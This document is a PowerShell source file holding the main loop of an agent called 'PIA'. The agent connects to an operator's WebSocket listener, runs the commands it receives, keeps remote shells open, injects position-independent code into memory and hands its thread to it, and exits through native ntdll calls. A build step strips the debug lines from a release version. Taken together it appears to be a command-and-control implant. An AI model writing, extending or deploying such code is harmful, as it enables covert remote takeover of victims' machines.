    # ── 90-main.ps1 ─ the main loop ───────────────────────────────────────────────
    # PIA's lifecycle: W_URL names the WebSocket listener - the only input, no fallback.
    # The first dial that fails ends the agent ('fail'). A session that drops is re-dialed
    # once, immediately; when that fails too the agent ends ('fail'). The session key and
    # the resolved address survive a re-dial; the shells do not (the panel reopens them).
    $ErrorActionPreference = 'Stop'
    Dbg '[1] start' ('pid ' + $PID + ' ps ' + $PSVersionTable.PSVersion) #dbg
    $script:wurl = ReadEnv 'W_URL'
    if (-not $script:wurl) {
        Dbg '[exit] W_URL not set' '' #dbg
        return 'fail'
    }
    $ready = $false
    try {
        $ready = Init-Ntdll
        if ($ready) { Init-Ntbind }
    } catch { $ready = $false }
    if (-not $ready) {
        Dbg '[exit] native layer unavailable' '' #dbg
        return 'fail'
    }
    Con ('[2] W_URL ' + $script:wurl) #dbg
    # The runtime's own name: minted once per process, the same on every re-dial.
    $script:sessionKey = '' + @(CallInst (CallStatic (ResolveM 'System.Guid') 'NewGuid' $null) 'ToString' @('D'))[0]
    $script:device = ''
    $redialed = $false
    $result = 'fail'
    while (-not $script:exiting) {
        # The identity is rebuilt per connection, so a changed hostname follows a reconnect.
        $hdrs = Build-Identity
        Dbg '[3] identity' ($script:device + ', ' + $hdrs.Split([char]10).Length + ' header lines') #dbg
        $w = $null
        try { $w = Ws-Open $script:wurl $hdrs } catch { $w = $null }
        if (-not $w) {
            Dbg '[exit] dial failed' $script:wurl #dbg
            break
        }
        $c = $w.c
        Con '[4] session up' #dbg
        while ($true) {
            $msg = $null
            try { $msg = Ws-Read $c } catch { $msg = $null }
            if ($msg -eq $null) { break }
            if ($msg.Length -lt 1) { break }
            $reply = DispatchCommand $msg
            if ($msg[0] -ne 3) { Con ('[cmd] 0x{0:x} corrId {1} -> status {2}' -f $msg[0], $script:corrId, [BitConverter]::ToUInt32($reply, 0)) } #dbg
            $sent = $false
            try { $sent = Ws-Send $c $reply 0 $reply.Length 2 } catch { $sent = $false }
            if (-not $sent) { break }
            if ($script:exiting) { break }
            if ($script:injectEntry -ne [IntPtr]::Zero) {
                $entry = $script:injectEntry
                $script:injectEntry = [IntPtr]::Zero
                Dbg '[0x0C] injected' ('handing this thread to the PIC agent at ' + $entry) #dbg
                # The hand-off is live code on a line of its own: a #dbg line exists only in
                # the debug flavor (build.ps1 drops it from the release), so the call must
                # never share one. While the injected agent lives it never returns.
                $entryFault = $null
                try { Invoke-InjectEntry $entry } catch { $entryFault = $_ }
                # Here only when the injected agent did not take the thread: the staged image
                # is released and this process goes on being the PowerShell agent.
                try { $null = Nt-Free $entry } catch { }
                if ($entryFault) { Dbg '[0x0C] entry returned' $entryFault.Exception.Message } #dbg
            }
        }
        try { Ws-Close $w } catch { }
        Shell-CloseAll
        Fs-ListingCloseAll
        if ($script:exiting) { $result = 'exit'; break }
        if ($redialed) { break }
        $redialed = $true
        Dbg '[5] session dropped' 're-dialing once' #dbg
    }
    if ($script:exiting) {
        # PIA's Exit: acknowledged, the shells torn down, then the process ends - through
        # ntdll, nothing runs after it.
        Con '[exit] by operator' #dbg
        try { $null = Nc $K.exit @([int]0) } catch { }
    }
    Con ('[exit] ' + $result) #dbg
    return $result
